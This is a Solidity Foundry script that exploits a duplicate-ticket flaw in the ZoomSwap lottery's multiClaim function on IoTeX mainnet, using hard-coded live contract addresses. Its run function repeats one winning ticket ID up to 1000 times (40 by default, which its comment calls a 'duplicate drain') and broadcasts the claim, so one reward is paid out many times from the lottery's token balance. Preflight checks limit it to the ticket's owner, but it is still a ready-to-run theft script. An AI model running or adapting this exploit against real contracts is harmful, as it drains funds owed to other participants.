// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import "forge-std/Script.sol";
import {console2} from "forge-std/console2.sol";

interface ILottery {
    function multiClaim(uint256[] calldata tickets) external;
    function getRewardView(uint256 ticket) external view returns (uint256);
}

interface ILotteryNFT {
    function ownerOf(uint256 tokenId) external view returns (address);
    function claimInfo(uint256 tokenId) external view returns (bool);
}

interface IERC20 {
    function balanceOf(address who) external view returns (uint256);
}

/// @title EX-92 ZoomSwap lottery multiClaim duplicate-ticket broadcast script
/// @notice NO-GO for a fresh attacker: multiClaim requires msg.sender == ownerOf(ticket)
///         for every entry. This guarded script only runs for the current owner of an
///         unclaimed winning ticket. Reads PRIVATE_KEY only from env; never stores keys.
///         Default `COPIES=40` is the ticket-527 duplicate drain; set COPIES=1 for a safe
///         single claim. Run without --broadcast for simulation/preflight only.
contract BroadcastMultiClaim is Script {
    uint256 constant CHAIN_ID = 4689; // IoTeX mainnet
    address constant LOTTERY = 0x743eAE3D00CA22d62276D245689f8a11257265a7;
    address constant LOTTERY_IMPL = 0xA68D79fA5A3Eb754E037cb70d39A082FDDa080bc;
    address constant LOTTERY_NFT = 0x68f4a9DC347a4325f15de0827591490AdD811b9a;
    address constant ZM = 0xf87aed04889a1dd0159d9C22B0D57b345Ab16dDD;
    bytes32 constant IMPL_SLOT = 0x360894a13BA1A3210667c828492Db98dcA3e2076cc3735a920a3ca505d382bbc;

    function run() external {
        require(block.chainid == CHAIN_ID, "WRONG CHAIN: expected IoTeX mainnet 4689");

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address caller = vm.addr(pk);
        uint256 ticketId = vm.envOr("TICKET_ID", uint256(527));
        uint256 copies = vm.envOr("COPIES", uint256(40));
        require(copies >= 1 && copies <= 1000, "COPIES out of range 1..1000");

        // ---- Preflight (aborts before any signature/broadcast) ----
        address impl = address(uint160(uint256(vm.load(LOTTERY, IMPL_SLOT))));
        require(impl == LOTTERY_IMPL, "ABORT: lottery proxy implementation changed");
        address owner = ILotteryNFT(LOTTERY_NFT).ownerOf(ticketId);
        require(owner == caller, "ABORT: sender is not owner of ticketId (no permissionless path)");
        require(!ILotteryNFT(LOTTERY_NFT).claimInfo(ticketId), "ABORT: ticket already claimed");
        uint256 reward = ILottery(LOTTERY).getRewardView(ticketId);
        require(reward > 0, "ABORT: ticket has zero reward / not winning");
        uint256 total = reward * copies;
        uint256 lotteryBal = IERC20(ZM).balanceOf(LOTTERY);
        require(total <= lotteryBal, "ABORT: total exceeds lottery ZM balance; lower COPIES");

        console2.log("chain_id:", block.chainid);
        console2.log("caller (must be ticket owner):", caller);
        console2.log("ticketId:", ticketId);
        console2.log("copies:", copies);
        console2.log("reward per copy (wei ZM):", reward);
        console2.log("total ZM out (wei):", total);
        console2.log("lottery ZM balance (wei):", lotteryBal);

        uint256[] memory ids = new uint256[](copies);
        for (uint256 i; i < copies; ++i) ids[i] = ticketId;

        vm.startBroadcast(pk);
        ILottery(LOTTERY).multiClaim(ids);
        vm.stopBroadcast();
    }
}
